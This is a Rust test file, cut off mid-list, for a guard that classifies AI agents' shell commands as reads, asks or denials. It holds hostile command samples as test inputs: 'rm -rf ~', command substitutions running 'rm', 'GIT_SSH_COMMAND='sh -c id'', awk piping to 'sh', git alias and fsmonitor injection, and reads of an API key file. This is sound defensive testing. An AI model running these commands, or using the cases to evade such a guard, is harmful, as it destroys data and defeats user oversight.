// The fixture home is /homes/u, not /home/u: macOS mounts /home on demand,
// and there each look at a path under it takes about 25 ms.

use super::hook::MCP_ASK;
use super::paths::{CREDENTIALS, credential, lexical, under};
use super::reads::{awk_pipes, reads_only};
use super::runs::runs;
use super::sed::sed_written;
use super::writes::redirected;
use super::*;

#[test]
fn named_locks_keep_the_command_permissions() {
    use super::permit::{Decision, decide};

    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.join(FILE), "Bash | npm publish | blocked by the group\n").unwrap();
    let native = |command: &str, mode| decide(data, ("alice", "openai"), &cwd, mode, "shell", &json!({"command":command}));
    let hooked = |command: &str| {
        let event = json!({"hook_event_name":"PreToolUse", "tool_name":"Bash", "tool_input":{"command":command}, "cwd":cwd});
        hook(data, None, &event.to_string())
    };
    for plain in [
        "git log -1",
        "touch scratch",
        "sed -i s/a/b/ f",
        "cat f > out",
        "cat f > /dev/null",
        "tee out",
        "npm publish",
        "sh -c 'cargo fmt --check && cargo nextest run'",
        "sh -c 'cargo build && npm publish'",
        "sh -c 'npm publish && cargo build'",
        "sh -c 'cargo build && sed -i s/a/b/ f'",
        "env -S 'sed -i s/a/b/ f'",
        "taskset -c 2 git log -1",
        "cat f && touch scratch",
        "sh",
    ] {
        for wrapper in ["lock build --", "verify --", "verify --task 12 --", "lock build -- collab verify --", "verify -- collab lock build --"] {
            let wrapped = format!("collab {wrapper} {plain}");
            assert_eq!(hooked(&wrapped), hooked(plain), "hook: {wrapped}");
            for mode in ["auto", "default", "plan"] {
                assert_eq!(native(&wrapped, mode), native(plain, mode), "{mode}: {wrapped}");
            }
        }
    }
    let refused = "collab verify -- npm publish";
    assert!(hooked(refused).unwrap().contains("blocked by the group"));
    assert!(matches!(native(refused, "auto"), Decision::Deny(_)));
    for invalid in ["collab verify npm publish", "collab verify --task 12 npm publish", "collab verify -- \"$PROGRAM\" f"] {
        assert!(hooked(invalid).is_some() && matches!(native(invalid, "auto"), Decision::Deny(_)), "{invalid}");
    }
    assert_eq!(native("collab lock build -- git log -1", "plan"), Decision::Allow);
    assert_eq!(native("collab lock build -- touch scratch", "default"), Decision::Ask);
    assert!(hooked("collab lock bad/name -- cat f").unwrap().contains(crate::cli::locks::NAME_ERROR));
    for invalid in ["collab lock bad/name -- cat f", "collab lock build -- \"$PROGRAM\" f", "collab lock build --"] {
        for mode in ["auto", "default", "plan"] {
            assert!(matches!(native(invalid, mode), Decision::Deny(_)), "{mode}: {invalid}");
        }
    }
    assert!(hooked("collab lock build -- cd /tmp; cat f > out").is_some());
    assert!(hooked("grep collab lock build -- sh -c 'npm publish'").is_none());
    for override_path in ["PATH=/tmp;", "COLLAB_HOME=.", "HOME=/tmp"] {
        let command = format!("{override_path} collab lock build -- cat f");
        assert_eq!(native(&command, "default"), Decision::Ask);
        assert!(matches!(native(&command, "plan"), Decision::Deny(_)));
    }
}

#[cfg(unix)]
#[test]
fn comparison_forms_keep_the_plain_commands_permissions() {
    use super::permit::{Decision, decide};

    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/alice");
    let main = "../../main";
    let main_bin = "../../main/target/release/prog";
    let other_bin = "../bob/target/release/prog";
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::create_dir_all(cwd.join(main_bin).parent().unwrap()).unwrap();
    std::fs::create_dir_all(cwd.join(other_bin).parent().unwrap()).unwrap();
    let verdict = |command: &str, mode: &str| decide(data, ("alice", "openai"), &cwd, mode, "shell", &json!({"command":command}));
    for (form, plain, read) in [
        (
            format!("git -C {main} log --oneline $(git -C {main} merge-base main collab/x)..collab/x"),
            format!("git -C {main} log --oneline deadbeef..collab/x"),
            true,
        ),
        (format!("for q in a b c; do {main_bin} --case \"$q\"; done"), format!("{main_bin} --case a; {main_bin} --case b; {main_bin} --case c"), false),
        (format!("BIN={other_bin}; \"$BIN\" --version"), format!("{other_bin} --version"), false),
        (format!("D={main}; git -C \"$D\" log -1"), format!("git -C {main} log -1"), true),
    ] {
        for command in [&form, &plain] {
            let event = json!({"hook_event_name":"PreToolUse", "tool_name":"Bash", "tool_input":{"command":command}, "cwd":cwd});
            assert_eq!(hook(data, Some("alice"), &event.to_string()), None, "{command}");
            assert_eq!(verdict(command, "auto"), Decision::Allow, "{command}");
            assert_eq!(verdict(command, "default"), if read { Decision::Allow } else { Decision::Ask }, "{command}");
            let plan = verdict(command, "plan");
            if read {
                assert_eq!(plan, Decision::Allow, "{command}");
            } else {
                assert!(matches!(plan, Decision::Deny(why) if why.contains("you are planning")), "{command}");
            }
        }
    }
    for command in [
        format!("git -C {main} log $(cat f)"),
        format!("git -C {main} log --oneline $(rm -rf {main}/x)..collab/x"),
        format!("git -C {main} log --oneline $(sh script)..collab/x"),
        format!("git -C {main} reset --hard $(git -C {main} merge-base main collab/x)"),
        format!("git -C {main} log --oneline $(git -C {main} merge-base --all main collab/x)..collab/x"),
        format!("git -C {main} log --oneline $(git -C {main} merge-base main collab/x)..collab/x > {main}/x"),
        format!("for q in a $items; do {main_bin} --case \"$q\"; done"),
        format!("for q in a; do {main_bin} --case \"$q\" > {main}/x; done"),
        format!("BIN=$unknown/{other_bin}; \"$BIN\" --version"),
        format!("BIN={other_bin}; \"$BIN\" --version > {main}/x"),
    ] {
        assert!(matches!(verdict(&command, "plan"), Decision::Deny(_)), "{command}");
    }
    let unknown_output = format!("git -C {main} log $(cat f)");
    assert!(matches!(verdict(&unknown_output, "plan"), Decision::Deny(why) if why.contains("Run the inner command separately")));
    assert_eq!(verdict(&unknown_output, "default"), Decision::Ask);
    for command in [
        format!("git -C {main} reset --hard $(git -C {main} merge-base main collab/x)"),
        format!("for q in a $items; do {main_bin} --case \"$q\"; done"),
        format!("BIN={other_bin}; \"$BIN\" --version > {main}/x"),
    ] {
        assert!(matches!(verdict(&command, "auto"), Decision::Deny(_)), "{command}");
    }
    std::fs::write(data.join(FILE), format!("Bash | {other_bin} --version | blocked by the group\n")).unwrap();
    for command in [format!("BIN={other_bin}; \"$BIN\" --version"), format!("{other_bin} --version")] {
        assert!(matches!(verdict(&command, "auto"), Decision::Deny(why) if why.contains("blocked by the group")), "{command}");
    }
}

#[test]
fn looking_up_a_command_does_not_run_it() {
    use super::permit::{Decision, decide};

    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    let check = |command| {
        let input = serde_json::json!({"command":command});
        let claude = serde_json::json!({"hook_event_name":"PreToolUse", "tool_name":"Bash", "tool_input":input, "cwd":cwd});
        let agy = serde_json::json!({"hookEventName":"PreToolUse", "cwd":cwd, "toolCall":{"name":"run_command", "args":{"CommandLine":command}}});
        (
            hook(data, Some("alice"), &claude.to_string()).is_none(),
            decide(data, ("alice", "openai"), &cwd, "default", "shell", &input),
            crate::harness::antigravity::hook(data, "alice", &cwd, &data.join("probe"), "fixture", &agy.to_string()),
        )
    };
    for command in ["command -v python3", "command -V python3", "which python3", "type node"] {
        let (claude, openai, agy) = check(command);
        assert!(claude, "{command}");
        assert_eq!(openai, Decision::Allow, "{command}");
        assert_eq!(agy["decision"], "allow", "{command}");
    }
    for command in ["python3", "command python3", "command -p python3", "exec python3", "command -v python3; python3"] {
        assert!(matches!(check(command).1, Decision::Deny(why) if why.contains("open to type into")), "{command}");
    }
    for command in [
        "cd ../../main && env GIT_DIR=.git git status",
        "cd ../../main && env GIT_WORK_TREE=. git status",
        "cd ../../main && env CARGO_TARGET_DIR=. cargo build",
        "cd ../../main && git -c core.fsmonitor=reader status",
        "cd ../../main && git -c alias.x='!reader' x",
        "cd ../../main && git --exec-path=/tmp status",
    ] {
        let (claude, openai, agy) = check(command);
        assert!(!claude, "{command}");
        assert!(matches!(openai, Decision::Deny(_)), "{command}");
        assert_eq!(agy["decision"], "deny", "{command}");
    }
}

#[test]
fn known_reads_pass_in_a_protected_directory() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/alice");
    let check = |command: &str| redirected(data, Some("alice"), &cwd, Some(Path::new("/homes/u")), command);
    for command in [
        "which python3",
        "date -u +%s",
        "taskset -c 7 df -h /",
        "timeout 5s ps -ef",
        "env LC_ALL=C time du /home",
        "/usr/bin/time -f '%e s' df -h /",
        "/usr/bin/time --format '%e s' df -h /",
        "/usr/bin/time --format='%e s' df -h /",
        "tern --version",
        "git tag --list 'v*'",
        "git tag",
        "git -C ../../main tag --contains HEAD",
        "git tag --no-contains=HEAD --merged main 'v*'",
        "git ls-remote --tags origin",
        "git remote get-url origin",
        "git rev-parse HEAD",
        "for f in a b; do cat \"$f\"; done",
        "for f in a b; do cat \"$f\" | head; done; ls",
        r#"for f in a b; do printf '%s\n' "$f"; done"#,
        "check() { date -u; df -h /; }; check",
        "git archive -o /tmp/collab-rules-archive.tar HEAD",
        "git -C ../../main archive HEAD web",
        "git archive --format=tar HEAD web src/app/logo.svg | wc -c",
        "git -C ../../main archive --output=/tmp/old.tar HEAD web",
        "git clone --no-hardlinks --no-checkout . /tmp/collab-rules-clone",
        "mkdir -p /tmp/collab-rules-dir/mshots",
        "S=/tmp/collab-rules-dir; mkdir -p \"$S/mshots\"",
        "mkdir -pv -m 700 -- /tmp/collab-rules-dir/a /tmp/collab-rules-dir/b",
    ] {
        assert!(check(&format!("cd ../../main && {command}")).is_none(), "{command}");
    }
    for command in [
        "date -s noon",
        "/usr/bin/time -o time.log df -h /",
        "not-a-known-reader --version",
        "git tag v1",
        "git tag --list --delete v1",
        "git tag --contains HEAD -d v1",
        "git tag --points-at HEAD -a v2 -m release",
        "git tag -f --merged main v1",
        "git ls-remote --upload-pack=other origin",
        "git remote set-url origin something",
        "git archive -o result.tar HEAD",
        "git archive --remote=origin -o /tmp/result.tar HEAD",
        "git archive --remote=origin HEAD web",
        "git archive --exec=other --remote=origin HEAD",
        "git archive --format=tar.gz HEAD web",
        "git archive --output=result.tar HEAD web",
        "git archive --output=../../trust.tar HEAD",
        "git archive HEAD web > web.tar",
        "git clone --no-hardlinks --no-checkout . ../bob/clone",
        "git clone --reference . . /tmp/collab-clone",
        "git clone --shared . /tmp/collab-clone",
        "mkdir -p mshots",
        "mkdir -p /tmp/collab-rules-dir/a mshots",
        "mkdir -p \"$UNSET_IN_ANY_TEST/mshots\"",
        "mkdir -p /tmp/collab-rules-dir/../../home/x",
        "mkdir -p /tmp",
        "mkdir --context=x /tmp/collab-rules-dir/a",
        "S=/tmp/collab-rules-dir; touch \"$S/mshots\" mshots",
        // a $ the shell keeps as text: a relative directory in main
        "S=/tmp/collab-rules-dir; mkdir -p '$S/mshots'",
        "S=/tmp/collab-rules-dir; mkdir -p \\$S/mshots",
        "S=/tmp/collab-rules-dir; mkdir -p \"\\$S/mshots\"",
        "T=/tmp/collab-rules-dir; S='$T'; mkdir -p \"$S\"",
        // split at the blank: b is a relative directory in main
        "S=\"/tmp/collab-rules-dir b\"; mkdir -p $S",
        "env GIT_DIR=../bob/.git git rev-parse HEAD",
        "env GIT_WORK_TREE=../bob git rev-parse HEAD",
        "env CARGO_TARGET_DIR=../bob cargo build",
        "git -c core.fsmonitor=other status",
        "git --exec-path=/tmp status",
        "git -c alias.x='!other' x",
        "rm -rf ~",
        "chmod -R 700 /home",
        "cp /tmp/fixture ../bob/a.txt",
        "echo text > a.txt",
        "git reset --hard HEAD",
        "git checkout other",
        "git commit -m other",
        "for c in rm ls; do \"$c\" a; done",
        "for f in a b; do eval \"$f\"; done",
        "for f in a b; do cat \"$f\" > out; done",
        "for f in a b; do cat \"$f\"; done; rm \"$f\"",
        "for f in 'x --pre=other'; do rg sample $f; done",
        "check() { rm x; }; check",
    ] {
        assert!(check(&format!("cd ../../main && {command}")).is_some(), "{command}");
    }
    let why = check("cd ../../main && printf '%s' null; rm x").unwrap();
    assert!(why.contains("rm") && why.contains("3") && !why.contains("null"), "{why}");
    let why = check("cd ../../main && >/dev/null rm x").unwrap();
    assert!(why.contains("rm") && why.contains("2") && !why.contains("null"), "{why}");
    let why = check("cd ../../main && /usr/bin/time -f '%e s' rm x").unwrap();
    assert!(why.contains("Command 2 (rm)") && !why.contains("%e s"), "{why}");
    // the recorded member loop: its label holds the variable inside a word
    for command in [
        "for m in fir moss; do echo \"== $m\"; git -C $m log --oneline main..HEAD | head; git -C $m status --short | head -20; done",
        "for m in fir moss; do echo \"== ${m} ==\"; cat ../$m/Cargo.toml; done",
    ] {
        assert!(check(&format!("cd .. && {command}")).is_none(), "{command}");
    }
    for command in [
        "for m in fir moss; do echo \"$m $(rm x)\"; done",
        "for m in fir moss; do echo \"$m $HOME\"; done",
        "for m in fir moss; do cat \"$mx\"; done",
        "for m in fir moss; do echo \"== $m\"; rm $m/x; done",
        "for m in fir moss; do echo \"== $m\" > $m.log; done",
        "for m in fir moss; do cat $m/*.rs; done",
        // an item makes no option: -r would read past what recursive saw
        "for m in r n; do grep -$m key ..; done",
        "for m in recursive count; do grep --$m key ..; done",
        // an item in a program's text makes it write: checked as written
        "for m in fir moss; do sed -n \"1p;w $m\" x; done",
        "for m in p w; do sed -n \"1$m out\" x; done",
        "for m in p e; do sed -n \"1$m\" x; done",
        "for m in a.rs b.rs; do sed -i \"s/x/y/\" $m; done",
        "for m in fir moss; do git -C x$m checkout main; done",
    ] {
        assert!(check(&format!("cd .. && {command}")).is_some(), "{command}");
    }
    let why = check("cd ../../main && for f in $(ls); do cat \"$f\"; done").unwrap();
    assert!(why.contains("command 2 (for)") && why.contains("Run plain reads in separate calls"), "{why}");
}

#[test]
fn awk_comparisons_in_a_protected_checkout_only_filter_lines() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("main");
    let check = |command| redirected(data, Some("alice"), &cwd, Some(Path::new("/homes/u")), command);
    for command in ["grep -n '' src/tui/panels.rs | awk -F: '$1>=850 && $1<=885' | wc -l", "awk '$2 > -10 && $2 < 20' input"] {
        assert_eq!(check(command), None, "{command}");
        assert!(reads_only(command), "{command}");
    }
    for command in [
        "awk '$1>=850 {print > \"out\"}' input",
        "awk '$1>=850 {print | \"reader\"}' input",
        "awk '$1>=850 {system(\"reader\")}' input",
        "awk -f program.awk '$1>=850' input",
        "gawk --include=program.awk '$1>=850' input",
        "awk '$1>=850' input > out",
        "awk 'NR>=2 {print > \"out\"}' input",
        "awk '{print | \"sh\"}' input",
        "awk '{\"date\" | getline d} END {print d}' input",
        "gawk '{print |& \"sh\"}' input",
        "awk '/a|b/ {print | \"sh\"}' input",
        "awk '{x = i++ / 2; print | \"sh\"; y = 1/2}' input",
        "awk '# \"\n{print | \"sh\"}' input",
        "gawk '@load \"filefuncs\"; {print}' input",
        "gawk '@include \"run.awk\"' input",
    ] {
        assert!(check(command).is_some(), "{command}");
        assert!(!reads_only(command), "{command}");
    }
    // `|` in a regex, a string or `||` pipes nowhere
    for program in ["/^@@ .*mod tests/ {keep=1} !/^@@/{if(NR<=4 || keep) print}", "/x|y/", "{print \"a|b\"}", "$1 ~ /a|b/ && NR > 2 || /c/"] {
        assert!(!awk_pipes(program), "{program}");
    }
    for program in ["{print | \"sort\"}", "{\"date\" | getline}", "{x = a / 2 | 1}", "{print i-- / 2 | \"sh\"}"] {
        assert!(awk_pipes(program), "{program}");
    }
}

#[cfg(unix)]
#[test]
fn in_place_sed_only_accepts_simple_scripts_on_real_scratch_paths() {
    let dir = tempfile::tempdir_in("/tmp").unwrap();
    let data = dir.path().join("data");
    let tree = data.join("worktrees/alice");
    let temp = dir.path().join("temp.txt");
    std::fs::create_dir_all(tree.join(".git")).unwrap();
    std::fs::create_dir_all(data.join("main")).unwrap();
    std::fs::write(&temp, "a").unwrap();
    let outside = tree.join("outside.txt");
    let link = dir.path().join("link.txt");
    std::os::unix::fs::symlink(&outside, &link).unwrap();
    let check = |command| refusal(&data, Some("alice"), "Bash", &serde_json::json!({"command":command}), &tree, true, false);
    for script in ["s/a/b/g", "1,2d", "1p", r"s/a\/b/c/"] {
        assert_eq!(check(format!("cd ../../main && sed -i -e '{script}' '{}'", temp.display())), None, "{script}");
    }
    assert_eq!(check(format!("cd '{}' && sed -i 's/a/b/' temp.txt", dir.path().display())), None);
    assert!(check(format!("true || cd '{}' && sed -i 's/a/b/' temp.txt", dir.path().display())).is_some());
    assert_eq!(check(format!("cd '{}' ; sed -i 's/a/b/' temp.txt", dir.path().display())), None);
    for script in ["s/a/b/e", "s/a/b/w file", "w file", "W file", "e something", "s/a/b/;w file"] {
        assert!(check(format!("sed -i '{script}' '{}'", temp.display())).is_some(), "{script}");
    }
    for path in [outside, link, data.join("main/../rules"), tree.join("../alice/a.txt")] {
        assert!(check(format!("sed -i 's/a/b/' '{}'", path.display())).is_some(), "{}", path.display());
    }
    assert!(check(format!("sed -i -f ed.sed '{}'", temp.display())).is_some());
    assert!(!reads_only(&format!("sed -i s/a/b/ '{}'", temp.display())));
}

#[cfg(unix)]
#[test]
fn in_place_sed_accepts_only_the_members_own_scratch_clone() {
    let account = crate::platform::scratch::tmp_test_account_dir();
    let group = tempfile::Builder::new().prefix("rules-").tempdir_in(account).unwrap();
    let dir = tempfile::tempdir_in("/tmp").unwrap();
    let data = dir.path().join("rules").join(group.path().file_name().unwrap().to_str().unwrap().strip_prefix("rules-").unwrap());
    let cwd = data.join("worktrees/alice");
    let alice = group.path().join("alice");
    let bob = group.path().join("bob");
    let clone = alice.join("4008/probe");
    let other_clone = bob.join("probe");
    let project = alice.join("real-project");
    let linked = alice.join("linked-worktree");
    for repo in [&clone, &other_clone, &project] {
        std::fs::create_dir_all(repo.join(".git/objects")).unwrap();
        std::fs::create_dir_all(repo.join(".git/refs")).unwrap();
        std::fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::create_dir_all(repo.join("src/browser/tests")).unwrap();
        std::fs::write(repo.join("src/browser/tests/probe.rs"), "from_secs(80)\n").unwrap();
    }
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.join("root"), format!("{}\n", project.display())).unwrap();
    std::fs::create_dir_all(&linked).unwrap();
    std::fs::write(linked.join(".git"), format!("gitdir: {}/.git/worktrees/linked\n", project.display())).unwrap();
    std::fs::write(linked.join("input"), "a").unwrap();
    std::fs::write(bob.join("plain.txt"), "a").unwrap();
    let escape = clone.join("escape.txt");
    std::os::unix::fs::symlink(bob.join("plain.txt"), &escape).unwrap();
    let check = |command: &str| denied(&data, Some("alice"), "Bash", &json!({"command":command}), &cwd, true, false);
    let command = format!("cd '{}' && sed -i 's/from_secs(80)/from_secs(45)/' src/browser/tests/probe.rs", clone.display());
    assert!(check(&command).is_none(), "{command}");
    for path in [other_clone.join("src/browser/tests/probe.rs"), project.join("src/browser/tests/probe.rs"), linked.join("input"), escape] {
        let refusal = check(&format!("sed -i s/a/b/ '{}'", path.display())).unwrap();
        assert_eq!(refusal.rule, "in-place");
        assert!(refusal.reason.contains(path.to_str().unwrap()), "{}", refusal.reason);
    }
    assert!(check(&format!("sed -i s/a/b/ '{}'", bob.join("plain.txt").display())).is_none());
    for command in [
        format!("cd '{}' && sed -i.bak s/a/b/ src/browser/tests/probe.rs", clone.display()),
        format!("cd '{}' && perl -pi -e 's/a/b/' src/browser/tests/probe.rs", clone.display()),
        format!("cd '{}' && sed -i 's/a/b/e' src/browser/tests/probe.rs", clone.display()),
        format!("cd '{}' && sed -i 's/a/b/' .git/HEAD", clone.display()),
    ] {
        assert_eq!(check(&command).unwrap().rule, "in-place", "{command}");
    }
    std::fs::write(data.join(FILE), "Bash | sed -i | group setting\n").unwrap();
    assert_eq!(check(&command).unwrap().rule, GROUP_RULE);
}

#[cfg(unix)]
#[test]
fn group_edit_rules_are_not_equivalent_to_the_built_ins() {
    let dir = tempfile::tempdir_in("/tmp").unwrap();
    let data = dir.path().join("data");
    let cwd = data.join("worktrees/alice");
    std::fs::create_dir_all(&cwd).unwrap();
    let scratch = dir.path().join("input");
    let rules = data.join(FILE);
    let edit = |command: &str, path: &Path| format!("{command} '{}'", path.display());
    for (needle, group_only, both, built_in_only, family) in [
        ("sed -i", edit("sed -i 's/a/b/'", &scratch), "sed -i s/a/b/ input", "sed -Ei s/a/b/ input", "in-place"),
        ("sed --in-place", edit("sed --in-place 's/a/b/'", &scratch), "sed --in-place s/a/b/ input", "gsed -i s/a/b/ input", "in-place"),
        ("perl -pi", edit("perl -pi -e 's/a/b/'", &scratch), "perl -pi -e 's/a/b/' input", "perl -i -pe 's/a/b/' input", "in-place"),
        ("git stash pop", "echo git stash pop".into(), "git stash pop", "git -C . stash pop", "stash"),
    ] {
        let check = |command: &str| denied(&data, Some("alice"), "Bash", &json!({"command":command}), &cwd, true, false).map(|d| d.rule);
        for setting in ["", &format!("Bash | {needle} | group setting\n")] {
            std::fs::write(&rules, setting).unwrap();
            assert_eq!(check(&group_only), (!setting.is_empty()).then_some(GROUP_RULE), "{group_only}");
            assert_eq!(check(both), Some(family), "{both}");
            assert_eq!(check(built_in_only), Some(family), "{built_in_only}");
            assert_eq!(broken(setting, "Bash", &json!({"command":built_in_only})), None, "{built_in_only}");
        }
    }
}

#[test]
fn sed_writes_a_file_named_with_or_without_a_blank() {
    for (script, file) in [("wout", "out"), ("1wout", "out"), ("Wout", "out"), ("s/a/b/wout", "out"), ("1p;w  out", "out"), ("/x/w out\np", "out")] {
        assert_eq!(sed_written(&["-n", script, "x"]), [file], "{script}");
        assert!(!reads_only(&format!("cd ../../main && sed -n '{script}' x")), "{script}");
    }
    assert_eq!(sed_written(&["-n", "-e", "p", "-e", "wout", "x"]), ["out"]);
    // a w in an address, a regex, replacement text or a label writes nothing
    for script in ["/word/p", "s/w/W/", "s/a/wide/g", "/w/,/W/d", "y/w/W/", "bw", "s/a/b/;p", r"\%w%p", "a w text"] {
        assert!(sed_written(&["-n", script, "x"]).is_empty(), "{script}");
        assert!(reads_only(&format!("cd ../../main && sed -n '{script}' x")), "{script}");
    }
}

#[test]
#[ignore = "measure alone on a pinned core"]
fn shell_verdict_cost() {
    use std::sync::atomic::Ordering::Relaxed;

    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/alice");
    std::fs::create_dir_all(data.join("main")).unwrap();
    std::fs::create_dir_all(&cwd).unwrap();
    let fixtures = [
        "command -v python3",
        "cd ../../main && taskset -c 2 df -h /",
        "cd ../../main && git tag --list",
        "cd ../../main && rm notes.txt",
        "git diff --stat",
        "sed -i 's/a/b/' /tmp/collab-rule-probe.txt",
    ]
    .map(|command| serde_json::json!({"command":command}));
    let n = std::env::var("COLLAB_BENCH_LOOPS").map_or(60_000usize, |v| v.parse().unwrap());
    let (allocs, bytes) = (crate::ALLOCS.load(Relaxed), crate::ALLOC_BYTES.load(Relaxed));
    let start = std::time::Instant::now();
    for i in 0..n {
        std::hint::black_box(verdict(data, Some("alice"), "Bash", &fixtures[i % fixtures.len()], &cwd, true, false));
    }
    let took = start.elapsed().as_nanos();
    println!("COLLAB_BENCH {} {} {took}", crate::ALLOCS.load(Relaxed) - allocs, crate::ALLOC_BYTES.load(Relaxed) - bytes);
}

#[test]
#[ignore = "measure alone on a pinned core"]
fn read_check_cost() {
    use std::sync::atomic::Ordering::Relaxed;
    let commands = ["git -C ../bob log --oneline -5", "git diff --stat", "rg -n example src", "cargo test -q", "cat Cargo.toml | head -20"];
    let count = 1_000_000;
    let allocs = crate::ALLOCS.load(Relaxed);
    let bytes = crate::ALLOC_BYTES.load(Relaxed);
    let start = std::time::Instant::now();
    for i in 0..count {
        std::hint::black_box(reads_only(std::hint::black_box(commands[i % commands.len()])));
    }
    let ns = start.elapsed().as_nanos() as f64 / count as f64;
    let allocs = (crate::ALLOCS.load(Relaxed) - allocs) as f64 / count as f64;
    let bytes = (crate::ALLOC_BYTES.load(Relaxed) - bytes) as f64 / count as f64;
    eprintln!("{ns:.1} ns, {allocs:.1} allocations, {bytes:.1} bytes per call");
}

#[test]
fn a_patch_check_the_manual_the_board_and_process_lists_are_reads() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/alice");
    let check = |command: &str| redirected(data, Some("alice"), &cwd, Some(Path::new("/homes/u")), command);
    // each read beside the form of it that writes or runs something else
    for (read, other) in [
        ("git apply --check /tmp/fix.patch", "git apply --check --apply /tmp/fix.patch"),
        ("git apply --check -p1 -R --stat /tmp/fix.patch", "git apply /tmp/fix.patch"),
        ("git -C ../bob apply --check /tmp/fix.patch", "git apply --check --directory=src /tmp/fix.patch"),
        ("git apply --numstat --summary --check /tmp/fix.patch", "git apply --check --3way /tmp/fix.patch"),
        ("tern docs", "tern docs --pane"),
        ("tern docs guide/remote --json", "tern docs --pane guide/remote"),
        ("tern docs search pane split --limit 5", "tern pane split"),
        ("uptime", "kill 1"),
        ("nproc", "renice -n 5 -p 1"),
        ("nproc --all --ignore=2", "nproc --all > cores"),
        ("findmnt -T /tmp", "mount /tmp"),
        ("pgrep -a vite", "pkill vite"),
        ("collab status", "collab restart"),
        ("collab status ../bob", "collab status --watch"),
        ("collab tasks", "collab tasks --clean"),
    ] {
        for place in ["cd ../../main", "cd ../bob"] {
            assert!(check(&format!("{place} && {read}")).is_none(), "{place} {read}");
            assert!(check(&format!("{place} && {other}")).is_some(), "{place} {other}");
        }
        assert!(reads_only(read), "{read}");
        assert!(!reads_only(other), "{other}");
    }
    // the recorded form: a plain read after `;`
    assert!(check("cd ../../main; nproc").is_none());
}

#[test]
fn a_patch_check_reads_no_credentials_nor_trust_records() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(data.join("trust"), "v1\n").unwrap();
    let key = crate::platform::paths::collab_home().unwrap().join("openai-api-key.json");
    let reason = |command: String| refusal(data, Some("bob"), "Bash", &json!({"command":command}), &cwd, false, false);
    assert!(reason(format!("git apply --check '{}'", key.display())).is_some());
    assert!(reason("git apply --check ../../trust".into()).is_some());
    assert!(reason("collab mcp-server add test https://example.invalid".into()).is_some());
    assert!(reason("git apply --check /tmp/fix.patch".into()).is_none());
    // git reads a relative patch from where -C puts it
    assert!(reason("git -C ../.. apply --check trust".into()).is_some());
    assert!(reason("cd /tmp && git -C ../.. --no-pager -C main apply --check ../trust".into()).is_none());
    assert!(reason(format!("git -C '{}' apply --check ../trust", data.join("main").display())).is_some());
    let mcp = crate::settings_paths::mcp_directory().unwrap();
    assert!(reason(format!("git -C '{}' apply --check mcp/test-patch-rules.json", mcp.parent().unwrap().display())).is_some());
    // from a -C this cannot follow, the check is no read: refused in main
    assert!(reason("cd ../../main && git -C \"$X\" apply --check fix.patch".into()).is_some());
    assert!(reason("cd ../../main && git -C /tmp apply --check fix.patch".into()).is_none());
    assert!(reason("git -C /tmp apply --check fix.patch".into()).is_none());
}

#[test]
fn side_effect_options_are_not_reads() {
    for command in [
        "git -c color.ui=false status",
        "git --config-env=color.ui=COLOR status",
        "git --exec-path=/tmp status",
        "git grep -O example",
        "git grep --open-files-in-pager example",
        "git diff --ext-diff",
        "git log --ext-diff",
        "git show --ext-diff",
        "git diff --output=out",
        "git show --textconv HEAD:example",
        "git log --show-signature",
        "git cat-file --filters HEAD:example",
        "git branch --edit-description",
        "git branch --list -Dexample",
        "rg --pre=reader example",
        "rg --pre-glob '*.txt' example",
        "rg --hostname-bin=reader example",
        "rg -z example",
        "xxd -r input output",
        "xxd input output",
        "tree -o out",
        "less -oout input",
        "less -O out input",
        "less --save-marks input",
        "file -C -m example",
        "diff --paginate a b",
        "sort --compress-program=reader input",
        "bat cache --build",
        "mawk -W exec example",
        "GIT_CONFIG_COUNT=0 git status",
        "GIT_EXTERNAL_DIFF=default git diff",
        "GIT_PAGER=cat git log",
        "GIT_PAGER=cat; git log",
        "GIT_SSH_COMMAND='sh -c id' git ls-remote origin",
        "GIT_SSH=/tmp/x git ls-remote origin",
        "GIT_ASKPASS=/tmp/x git ls-remote origin",
        "GIT_PROXY_COMMAND=/tmp/x git ls-remote origin",
        "GIT_TRACE=/tmp/out git ls-remote origin",
        "GIT_TRACE_PACKET=/tmp/out git ls-remote origin",
        "GIT_SSH_COMMAND=x; git ls-remote origin",
    ] {
        assert!(!reads_only(command), "{command}");
    }
    for command in
        ["git ls-remote origin", "git -C dir log", "git diff --stat", "rg -n example", "git grep -n example", "git --no-pager log", "xxd -l 8 example"]
    {
        assert!(reads_only(command), "{command}");
    }
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = data.join("worktrees/alice");
    let check = |command| redirected(data, Some("alice"), &cwd, None, command);
    assert!(check("git -c color.ui=false -C ../bob status").is_some_and(|why| why.contains("-c")));
    // the project's test runner is held as cargo test
    assert_eq!(check("cd ../bob && cargo test -q"), None);
    assert!(check("cd ../bob && cargo nextest run").is_some());
}

#[test]
fn a_command_that_only_reads_is_told_from_one_that_writes() {
    for c in [
        "cat src/main.rs",
        "grep -rn 'fn main' src | head -20",
        "cd src && ls -la; wc -l *.rs",
        "sed -n '10,40p' src/lib.rs",
        "git -C ../bob log --oneline -5 && git diff main -- src",
        "find . -name '*.rs' 2>/dev/null | sort | uniq",
        "rg foo >&2",
        "cat <<EOF\nnot a command > x\nEOF",
        "cargo test -q",
    ] {
        assert!(reads_only(c), "{c}");
    }
    for c in [
        "echo hi > notes.txt",
        "cat a >> b",
        "sed -i 's/a/b/' f",
        "sed -n '1w out' f",
        "find . -name x -delete",
        "find . -exec rm {} ;",
        "git commit -m x",
        "git -c core.x=1 checkout main",
        "git diff --output=x",
        "sort -o out in",
        "uniq in out",
        "cat $(rm -rf x)",
        "cat `rm x`",
        "cargo install ripgrep",
        "ls; rm -rf target",
        "cat x | tee y",
